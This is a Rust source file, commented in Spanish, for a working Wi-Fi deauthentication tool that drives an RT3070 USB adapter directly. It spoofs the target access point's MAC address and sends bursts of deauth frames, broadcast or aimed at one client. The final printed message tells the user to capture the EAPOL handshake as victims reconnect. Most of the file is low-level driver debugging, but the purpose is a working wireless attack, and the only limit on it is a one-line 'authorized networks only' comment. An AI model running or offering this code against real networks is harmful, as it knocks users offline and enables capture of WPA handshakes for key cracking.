// TX de deauth dirigido por USB crudo (EP 0x01) — mismo formato que tx.rs
// (TXINFO + TXWI + 802.11) pero con frame deauth (subtype 12) al objetivo.
// Uso: rt3070_deauth <BSSID> [canal] [count] [DA|broadcast] [reason] [delay_ms]
// E0-20 fase 2: reason 7 por defecto, ráfaga de 8 broadcast / 5 dirigido,
// 100 ms de separación y 1 Mbps (CCK) para alcance. Sin radiotap: este es
// acceso USB crudo (TXINFO + TXWI + 802.11), no inyección pcap.
// Requiere rt3070_init previo (firmware + radio ON + canal).
// Solo redes propias/autorizadas.
mod common;

use common::*;
use std::process::exit;

fn parse_mac(s: &str) -> [u8; 6] {
    let parts: Vec<u8> = s.split([':', '-']).filter_map(|p| u8::from_str_radix(p, 16).ok()).collect();
    if parts.len() != 6 {
        eprintln!("❌ MAC inválida: {s} (formato AA:BB:CC:DD:EE:FF)");
        exit(2);
    }
    [parts[0], parts[1], parts[2], parts[3], parts[4], parts[5]]
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let bssid = args.get(1).map(|s| s.clone()).unwrap_or_else(|| {
        eprintln!("Uso: rt3070_deauth <BSSID> [canal] [count] [DA|broadcast] [reason] [delay_ms]"); exit(2);
    });
    let bssid = parse_mac(&bssid);
    let chan: u8 = args.get(2).map(|s| s.parse().unwrap_or(11)).unwrap_or(11);
    let count: u32 = args.get(3).map(|s| s.parse().unwrap_or(10)).unwrap_or(10);
    // MAC origen: la nuestra (spoof). Default: DE:AD:BE:EF:13:37
    let src = [0xDE, 0xAD, 0xBE, 0xEF, 0x13, 0x37u8];
    // DA: broadcast (default) o MAC de cliente. Reason 7 (class 3) y 100 ms.
    let da = match args.get(4).map(|s| s.to_ascii_lowercase()) {
        Some(s) if s == "broadcast" || s.is_empty() => [0xff; 6],
        Some(s) => parse_mac(&s),
        None => [0xff; 6],
    };
    let reason: u16 = args.get(5).and_then(|s| s.parse().ok()).unwrap_or(7);
    let delay_ms: u64 = args.get(6).and_then(|s| s.parse().ok()).unwrap_or(100);

    let h = open_rt3070().expect("abrir RT3070 (usa rt3070_init antes)");

    // Endpoint bulk OUT de TX. El chip expone 0x01..0x06 (descriptor real).
    // Linux reparte los OUT por orden: AC_VO=0x01, AC_VI=0x02, AC_BE=0x03,
    // AC_BK=0x04, BEACON=0x05... y elige el endpoint de la COLA, no siempre
    // el 0x01. Override para A/B: RT3070_EPTX=03
    let ep_tx: u8 = std::env::var("RT3070_EPTX").ok()
        .and_then(|v| u8::from_str_radix(v.trim_start_matches("0x"), 16).ok())
        .unwrap_or(0x01);

    // MAC/BSSID del transmisor (direcciones corregidas)
    // FIX 2026-11-28b: el frame de deauth lleva SA = AP (spoof). El registro
    // MAC_ADDR de la tarjeta debe coincidir con esa SA o el MAC puede filtrar
    // el frame antes de transmitirlo (TXDONE=true pero 0 frames en el aire).
    let bw0: u32 = u32::from_le_bytes(bssid[0..4].try_into().unwrap());
    let bw1: u32 = 0x0000_0000 | (bssid[4] as u32) | ((bssid[5] as u32) << 8);
    reg_write(&h, MAC_ADDR_DW0, bw0).unwrap();
    reg_write(&h, MAC_ADDR_DW1, bw1).unwrap();
    reg_write(&h, MAC_BSSID_DW0, bw0).unwrap();
    reg_write(&h, MAC_BSSID_DW1, bw1).unwrap();
    let _ = src; // se mantiene solo para firma del comando; SA real = AP

    // Reconfigurar canal (RF real) + PA
    if let Err(e) = config_channel_rt3070(&h, chan) { println!("⚠️ canal: {e:?}"); }
    let _ = enable_tx_pa(&h);

    // Frame deauth: subtype 12 (0xC0), reason configurable (7 = class 3).
    // SA y BSSID = AP; DA = broadcast o MAC del cliente.
    let mut f = Vec::new();
    f.extend_from_slice(&[0xC0, 0x00]); // FC: mgmt, subtype 12 (deauth)
    f.extend_from_slice(&[0x00, 0x00]); // duration
    f.extend_from_slice(&da);           // DA
    f.extend_from_slice(&bssid);        // SA = AP
    f.extend_from_slice(&bssid);        // BSSID = AP
    f.extend_from_slice(&[0x00, 0x00]); // seq
    f.extend_from_slice(&reason.to_le_bytes());

    // FIX 2026-11-28: rt2800usb_write_tx_desc() pone
    //   TXINFO_W0_USB_DMA_TX_PKT_LEN = roundup(skb->len,4) - TXINFO_DESC_SIZE
    // es decir SOLO TXWI+802.11+pad, SIN los 4 bytes de TXINFO. Además
    // rt2800usb_get_tx_data_len() añade 4 bytes de USB end-pad al transfer.
    // Antes: total = 4+20+frame (4 de más) y sin end-pad → el chip aceptaba
    // 2 paquetes y luego daba ERR Timeout, sin TXDONE ni salida al aire.
    // Construye el URB para un PACKETID dado. Linux pone
    // PACKETID_ENTRY = (entry_idx % 3) + 1, o sea que CONSECUTIVOS cambian.
    // Nuestra version previa mandaba siempre entry=1 (packet_id=1); si el
    // firmware del RT3070 usa ese id para seguir la pista de las 3 entradas
    // de la cola, repetirlo puede bloquear la cola tras llenar los buffers
    // USB (2 URBs). RT3070_VARPID=1 para ciclar 1..3 (A/B 2026-12-14).
    let build_frame = |packet_id: u32| -> Vec<u8> {
        let txwi_full = txwi_bytes(f.len() as u16, false, packet_id);
        let mut payload = Vec::new();
        payload.extend_from_slice(&txwi_full[..txwi_len()]);
        payload.extend_from_slice(&f);
        while payload.len() % 4 != 0 { payload.push(0); } // L2/802.11 pad
        let total = payload.len() as u16;                 // PKT_LEN (sin TXINFO)
        let info_w0: u32 = (total as u32) | (1 << 24) | (2 << 25); // WIV=1, QSEL=2
        let mut out = Vec::new();
        out.extend_from_slice(&info_w0.to_le_bytes());    // TXINFO (4 B)
        out.extend_from_slice(&payload);                  // TXWI + frame + pad
        out.extend_from_slice(&[0u8; 4]);                 // USB end-pad (4 B)
        // RT3070_PAD=N: rellenar el URB hasta múltiplo de N (A/B 2026-12-14:
        // quirk xHCI/WinUSB con paquetes bulk cortos tras 2 URBs?).
        let pad_to: usize = std::env::var("RT3070_PAD").ok()
            .and_then(|v| v.parse().ok()).unwrap_or(0);
        if pad_to > 0 {
            let rem = out.len() % pad_to;
            if rem != 0 { out.resize(out.len() + pad_to - rem, 0); }
        }
        out
    };
    let frame = build_frame(1);

    println!("Deauth BSSID={} DA={} reason={} canal={} x{} delay={}ms ep={:#04x} (frame {} B, TX {} B)",
        bssid.map(|b| format!("{b:02X}")).join(":"),
        da.map(|b| format!("{b:02X}")).join(":"), reason, chan, count, delay_ms, ep_tx, f.len(), frame.len());

    // USB DMA config. Receta seleccionable por entorno (A/B sin recompilar):
    //   RT3070_DMA=sano        → escribe 0x00e01418 (valor "sano" de noviembre)
    //                            en vez de USB_DMA_CFG_VALUE (Linux exacto).
    //   RT3070_RESETDMA=1      → pulso previo TX_CLEAR|PHY_CLEAR.
    //   RT3070_MCU_CMDS=1      → 3 escrituras 16-bit 0x308c/0x308e por frame.
    //
    // MEDIDO 2026-12-14 (cont.123): la receta completa de "noviembre" (pulso +
    // SANO + cmds 0x308c) deja el DMA de TX atascado en 2 URBs (cont.121/122).
    // Sin pulso y con USB_DMA_CFG_VALUE el DMA drena (cont.116: 90-97k frames
    // escritos con TXDONE). El firmware es dueño de USB_DMA_CFG: tras escribir
    // SANO se vuelve a leer 0xc1c12d80. Y 0x308c/0x308e son registros de la
    // RT73 (PHY_CSR3), NO el mailbox del RT3070 (que es 0x7010/0x7012 + 0x0404
    // según vendor.pcap): esas 3 escrituras no llegan al MCU del RT3070.
    // Defaults = receta que drena. 0x308c/0x308e queda solo para reproducir
    // la receta de noviembre en un A/B.
    // USB DMA + TX armado (receta compartida con la sonda WPS).
    // Historial y motivo del default: ver `arm_tx_dma()` en common.rs.
    // RT3070_SETMAC=1: escribir MAC_ADDR/BSSID como hace tx.rs. El driver Linux
    // escribe la MAC en `rt2800_config_intf`, que nuestro init no toca; si el
    // USB_MODE_RESET deja MAC_ADDR a 0, el MAC puede descartar el frame sin
    // contarlo (TX_STA_CNT*=0). A/B 2026-12-14.
    if std::env::var("RT3070_SETMAC").map(|v| v != "0").unwrap_or(false) {
        let m = std::env::var("RT3070_MAC").ok()
            .map(|s| parse_mac(&s)).unwrap_or([0xDE, 0xAD, 0xBE, 0xEF, 0x13, 0x37]);
        let dw0 = u32::from_le_bytes(m[0..4].try_into().unwrap());
        let dw1 = (m[4] as u32) | ((m[5] as u32) << 8);
        let _ = reg_write(&h, MAC_ADDR_DW0, dw0);
        let _ = reg_write(&h, MAC_ADDR_DW1, dw1);
        let _ = reg_write(&h, MAC_BSSID_DW0, dw0);
        let _ = reg_write(&h, MAC_BSSID_DW1, dw1);
        println!("  SETMAC {} (ADDR/BSSID escritos)", m.map(|b| format!("{b:02X}")).join(":"));
    }
    arm_tx_dma(&h);

    let mut ok = 0;
    // Drenar la FIFO antes de empezar: una entrada vieja se lee como TXDONE
    // propio (falso positivo medido, cont.118 "TXDONE rezagado").
    let stale = drain_tx_status(&h, 16);
    if !stale.is_empty() {
        println!("  [pre] {} entradas viejas de TX_STA_FIFO descartadas", stale.len());
    }
    // RT3070_RX_PUMP=ms: sondear el bulk IN entre frame y frame. Hipótesis
    // (2026-12-14, cont.123): el firmware no libera los buffers de TX del USB
    // hasta que el host consume el pipe RX (en Linux las 128 RX URBs están
    // siempre pendientes). Medido: 2 URBs aceptados y NAK permanente sin
    // ninguna lectura → probar si con RX activo la cola drena.
    let rx_pump: u64 = std::env::var("RT3070_RX_PUMP").ok()
        .and_then(|v| v.parse().ok()).unwrap_or(0);
    let mut rx_bytes = 0usize;
    let var_pid = std::env::var("RT3070_VARPID").map(|v| v != "0").unwrap_or(false);
    // RT3070_RX_DRAIN=1: vaciar el bulk-IN por completo antes de cada frame
    // (no una sola lectura). Hipótesis 2026-12-14: TXRXQ_PCNT(0x0438) muestra
    // RX0Q (bits24-31) creciendo (0x3c→0x3e) mientras TX0Q/TX1Q/TX2Q quedan a
    // 0: si el PBF compartido se llena de RX sin drenar, no hay páginas para
    // TX y el EP OUT devuelve NAK tras 2 URBs. Se imprime TXRXQ_PCNT antes y
    // después de la ráfaga para verlo en el propio dato (no por fe).
    let rx_drain = std::env::var("RT3070_RX_DRAIN").map(|v| v != "0").unwrap_or(false);
    let qcnt = |tag: &str| {
        let pcnt = reg_read(&h, TXRXQ_PCNT).unwrap_or(0xffff_ffff);
        let dma = reg_read(&h, USB_DMA_CFG).unwrap_or(0);
        let c0 = reg_read(&h, 0x170c).unwrap_or(0);
        let c1 = reg_read(&h, 0x1710).unwrap_or(0);
        println!("  [{tag}] TXRXQ_PCNT=0x{pcnt:08x} (TX0={} TX1={} TX2={} RX0={}) USB_DMA=0x{dma:08x} TX_STA_CNT0=0x{c0:08x} TX_STA_CNT1=0x{c1:08x}",
            pcnt & 0xff, (pcnt >> 8) & 0xff, (pcnt >> 16) & 0xff, (pcnt >> 24) & 0xff);
    };
    let mut rx_pkts = 0usize;
    qcnt("pre-burst");
    for i in 0..count {
        mcu_cmds_november(&h);
        if rx_drain {
            // Vaciar hasta que el endpoint no tenga más datos (timeout corto).
            let mut buf = vec![0u8; 32768];
            for _ in 0..128 {
                match h.read_bulk(0x81, &mut buf, std::time::Duration::from_millis(5)) {
                    Ok(n) if n > 0 => { rx_bytes += n; rx_pkts += 1; }
                    _ => break,
                }
            }
        } else if rx_pump > 0 {
            let mut buf = vec![0u8; 8192];
            if let Ok(n) = h.read_bulk(0x81, &mut buf, std::time::Duration::from_millis(rx_pump)) {
                rx_bytes += n;
            }
        }
        let urb = if var_pid { build_frame((i % 3) + 1) } else { frame.clone() };
        match h.write_bulk(ep_tx, &urb, std::time::Duration::from_millis(1000)) {
            Ok(_) => {
                ok += 1;
                if i < 3 || i % 10 == 0 { println!("  [{i}] deauth enviado ✅"); }
            }
            Err(e) => {
                println!("  [{i}] ERR {e:?}");
                std::thread::sleep(std::time::Duration::from_millis(50));
            }
        }
        // Drenar TX_STA_FIFO tras cada frame: si se llena, el bulk OUT siguiente
        // da timeout (medido 2026-11-22: 2/8 frames y luego ERR Timeout).
        for line in drain_tx_status(&h, 8) {
            println!("  [status] {line}");
        }
        if i < 6 && std::env::var("RT3070_QCNT").map(|v| v != "0").unwrap_or(false) {
            qcnt("post-tx");
        }
        std::thread::sleep(std::time::Duration::from_millis(delay_ms));
    }
    // Feedback real del chip: cada frame con PACKETID≠0 deja TXDONE en la FIFO
    for line in drain_tx_status(&h, 16) {
        println!("  [status] {line}");
    }
    println!("\n{ok}/{count} deauth frames escritos al chip");
    if rx_pump > 0 { println!("  RX pump: {rx_bytes} B leidos del bulk IN durante la rafaga"); }
    if rx_drain { println!("  RX drain: {rx_pkts} lecturas con datos, {rx_bytes} B"); }
    if rx_drain || std::env::var("RT3070_QCNT").map(|v| v != "0").unwrap_or(false) {
        qcnt("post-burst");
    }
    if ok > 0 {
        println!("➡️  Verifica: la captura Npcap (otro driver u otra tarjeta) debería");
        println!("   mostrar EAPOL: el cliente se reconecta → handshake capturable.");
        println!("   (Las líneas [status] TXDONE success=true confirman TX real)");
    }
}
